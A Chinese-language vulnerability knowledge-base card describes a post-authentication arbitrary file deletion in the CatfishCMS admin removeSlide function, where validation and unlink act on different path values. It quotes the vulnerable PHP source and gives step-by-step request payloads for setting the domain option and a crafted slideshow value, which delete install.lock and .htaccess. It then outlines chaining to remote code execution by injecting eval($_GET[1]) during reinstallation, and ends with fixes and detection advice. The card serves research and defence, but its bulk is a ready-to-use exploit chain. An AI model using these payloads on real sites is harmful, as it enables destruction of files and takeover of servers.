---
id: web-php-catfishcms-removeslide-slide-domain-unlink-file-delete
title: CatfishCMS 后台 removeSlide 参数不一致任意文件删除：isLegalPicture 校验原始 slide_pic，unlink 却删 str_replace(站点域名,'',slide_pic) 后的路径，改 domain 选项即可删任意文件
type: scenario
domain: web
path: web/php
technique: catfishcms-removeslide-domain-str-replace-unlink-arbitrary-delete
tags:
- php
- catfish
- cms
- file-delete
- unlink
- parameter-inconsistency
- str-replace
- post-auth
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1323
  verified_at: '2026-12-16T14:36:55+08:00'
  notes: 已对照原文核对：图02 removeSlide 源码（isLegalPicture 校验原始 slide_pic，unlink 用 str_replace(domain,'',slide_pic) 后的 $yfile，与卡内源码一致）、图03 slideshow 参数未过滤入库、图04 站点域名前端提示仅 http:// 或 https:// 开头并以 / 结尾、图05 域名不相符可访问 /admin/Index/web.html、图06-10 构造 domain=/data/b/111.jpg + slideshow=/data/b/111.jpgapplication/install.lock/data/b/111.jpg 重放删除包响应 true，成立；4.8.75 为环境版本，未写 affected_versions 正确；与 lmxcms 等删除卡机制不同，非重复。
url: /docs/web/php/web-php-catfishcms-removeslide-slide-domain-unlink-file-delete/
draft: false
kb_aliases:
- CatfishCMS 任意文件删除
- removeSlide 任意文件删除
- isLegalPicture 绕过
- 参数不一致任意文件删除
- str_replace 站点域名 unlink
- 删 install.lock 重装
---

## 一句话结论

CatfishCMS 后台删除幻灯片的 `removeSlide()` 里，`isLegalPicture($slide['slide_pic'])` 校验的是原始 `slide_pic`（图片后缀白名单 + dirname 含 `/data/`），真正 `@unlink` 的却是 `$yfile = str_replace(站点域名选项, '', slide_pic)` 之后的值；而 `slide_pic` 来自新增/修改幻灯片时未过滤的 `slideshow` 参数，站点域名（options 表 `domain`）可在后台「系统设置 → 网站信息」改任意字符串。把 `domain` 设为 `/data/b/111.jpg`、`slideshow` 设为 `/data/b/111.jpg<目标相对路径>/data/b/111.jpg`，即可通过校验且替换后 `$yfile` 恰为目标相对路径，删除站内任意文件（如 `application/install.lock`、`application/.htaccess`），进而删锁重装 getshell。

## 原理

- 漏洞源码（后台删除幻灯片，`removeSlide()`）：
  ```php
  $slide = Db::name('slide')->where('slide_id', Request::instance()->post('id'))
      ->field('slide_pic')->find();
  $yuming = Db::name('options')->where('option_name', 'domain')
      ->field('option_value')->find();
  $yfile = str_replace($yuming['option_value'], '', $slide['slide_pic']);
  if(!empty($yfile) && $this->isLegalPicture($slide['slide_pic'])){
      $yfile = substr($yfile, 0, 1) == '/' ? substr($yfile, 1) : $yfile;
      $yfile = str_replace('/', DS, $yfile);
      @unlink(APP_PATH . '..' . DS . $yfile);
  }
  ```
- `slide_pic` 的来源：添加/修改幻灯片时 `Db::name('slide')->insert(['slide_name'=>htmlspecialchars(post('mingcheng')), 'slide_pic'=>post('slideshow'), ...])`，`slideshow` 参数完全未检查直接入库。
- `domain` 的来源：options 表 `option_name='domain'`（站点域名，后台「系统设置 → 网站信息」）。前端只提示“域名要以 http:// 或 https:// 开头，以 / 结尾”，后端没有校验，Burp 把 `domain` 改成任意值即写入 options 表。
- `isLegalPicture` 只做两件事：① 扩展名是否图片白名单；② dirname 是否含 `/data/`（`dirname('/data/a/a.jpg')='/data/a'` 含 `/data/`，而 `dirname('/data/a.jpg')='/data'` 不含，所以必须是两级目录）。注意它校验的是**原始** `slide_pic`。
- **校验对象与使用对象不一致**：unlink 用的是 `str_replace($yuming['option_value'], '', $slide['slide_pic'])` 之后的值，且 str_replace 的搜索串 `$yuming['option_value']`（domain 选项）本身也由攻击者控制。
- 构造：domain = `/data/b/111.jpg`；slide_pic = `/data/b/111.jpg` + `application/install.lock` + `/data/b/111.jpg`。原始值以 `.jpg` 结尾、dirname 含 `/data/` → 过 `isLegalPicture`；str_replace 把两处 `/data/b/111.jpg` 都替换为空 → `$yfile = application/install.lock`；`@unlink(APP_PATH.'..'.DS.'application/install.lock')` 删除目标文件。
- 删除两个关键文件即可打通 getshell：删 `application/install.lock` 解除安装锁允许重装；删 `application/.htaccess` 解除 application 目录的 Web 访问限制，使重装写出的 `application/database.php` 能被直接请求（重装时数据库名未转义注入 `database.php`）。
- 后台细节：登录后若出现“您使用的域名和系统记录的域名不相符”，可绕过页面直接访问 `/admin/Index/web.html`；改 domain 前要先抓下修改/删除幻灯片的数据包，因为改完后端页面 js/css 会加载不出来。

## 触发条件

- 已取得 CatfishCMS 后台管理员权限（post-auth）。
- 存在删除幻灯片 `removeSlide()` 的 `str_replace(domain, '', slide_pic)` + `@unlink` 逻辑（文章截图环境为 CatfishCMS 4.8.75）。
- 管理员能在「系统设置 → 网站信息」修改站点域名 `domain`，且后端不校验格式（前端限制用 Burp 绕过）。
- PHP 进程对目标文件有删除权限；目标路径相对站点根 `APP_PATH.'..'` 可表达（站内文件皆可）。
- 构造的 slide_pic 能过 `isLegalPicture`（以图片后缀结尾且 dirname 含 `/data/`）。

## 利用步骤

1. 登录后台，抓三处数据包：「系统设置 → 网站信息」保存包（含 `domain`）、修改/添加幻灯片包（含 `slideshow`/`slideId`）、删除幻灯片包（含 `id`/`verification`）。
   - 若被“域名不相符”页拦住，直接访问 `/admin/Index/web.html`；改 domain 前先保存好这些包。
2. 在「网站信息」保存包中把 `domain` 改成 `/data/b/111.jpg` 并放行 → options 表 `domain` 的 `option_value` 变为 `/data/b/111.jpg`（图 06/07）。
3. 修改幻灯片的包中把 `slideshow` 改成 `/data/b/111.jpgapplication/install.lock/data/b/111.jpg`（`slideId=1`），放行入库（图 08/09）。
4. 用抓到的删除幻灯片包重放一次（`id=1&verification=...`）→ 响应 `true`（图 10），`application/install.lock` 被删除。
5. 同法删 `application/.htaccess`：把另一张幻灯片 `slideshow` 改成 `/data/b/111.jpgapplication/.htaccess/data/b/111.jpg`，再重放删除包。
6. 后续：删 install.lock 后重装，删 .htaccess 后可直接访问 `application/database.php`，安装向导数据库名填 `',eval($_GET[1]),'`，访问 `/application/database.php?1=phpinfo();` 触发 RCE（详见关联卡）。

## PoC

```text
# 1) 后台「系统设置 → 网站信息」保存包改 domain（前端格式校验被 Burp 绕过）
domain=/data/b/111.jpg

# options 表: option_name=domain -> option_value=/data/b/111.jpg

# 2) 修改幻灯片包，slideshow 原样入库
mingcheng=&miaoshu=&lianjie=http%3A%2F%2Fwww.catfish-cms.com&slideshow=/data/b/111.jpgapplication/install.lock/data/b/111.jpg&slideId=1&fileselect%5B%5D=&verification=<校验值>

# 3) 重放删除幻灯片包
id=1&verification=<校验值>
# 响应 true

# 4) 服务端计算：
# $yfile = str_replace('/data/b/111.jpg', '', '/data/b/111.jpgapplication/install.lock/data/b/111.jpg')
#        = 'application/install.lock'
# @unlink(APP_PATH . '..' . DS . $yfile)  => 删除 application/install.lock
```

## 变体与关联

- 变体：只要校验函数与删除函数使用的路径形态不一致（校验原值、删除替换后值），都可套用“两侧包裹同一可替换串”的构造：slide_pic = `<domain串><目标路径><domain串>`，并保证原值能过扩展名白名单 + dirname 含 `/data/` 检查。
- 变体：任意文件删除可删 `application/.htaccess`（暴露 application 下 PHP）、`install.lock`（解锁重装）；同类“删锁重装”链见 Discuz、Hsycms、DouPHP 等卡。
- 关联：[[web-php-var-overwrite-files-tmpname-unlink-arbitrary-delete]]、[[web-php-luckmall-admin-file-delete-filepaths-traversal-unlink]]、[[web-php-cmseasy-image-deleteimg-dir-traversal-file-delete]]、[[web-generic-file-inclusion-emlogpro-tpl-upload-origin-image-unlink-delete]]、[[web-php-catfishcms-reinstall-database-name-eval-database-php-injection]]。
- 边界：非管理员不可达；`domain` 选项不可改或 slide_pic 校验用真实路径（realpath）比对时失效；目标文件 Web 进程无删除权限（如属主 root）时失败；`isLegalPicture` 若额外校验文件真实存在则需要先有满足条件的上传路径。

## 检测与防御

- 修复：unlink 前对最终路径做 `realpath` 并限定在允许的 data 目录前缀内；校验与删除使用同一个规范化变量；`domain` 等 options 值在服务端做格式白名单校验。
- 加固：后台最小权限；`install.lock`、`.htaccess` 等关键文件设为 Web 进程不可删除（属主 root/只读）；上线后删除 install 目录；开启后台操作日志。
- 检测：options 表 `domain` 被改为非 URL 形态（含 `/data/`、`.jpg`）；`slide_pic` 出现重复域名串或跨目录路径；删除幻灯片请求后立刻出现 `/install` 访问；`application/install.lock`、`application/.htaccess` 消失；安装向导被重新访问或 `database.php` 被修改。
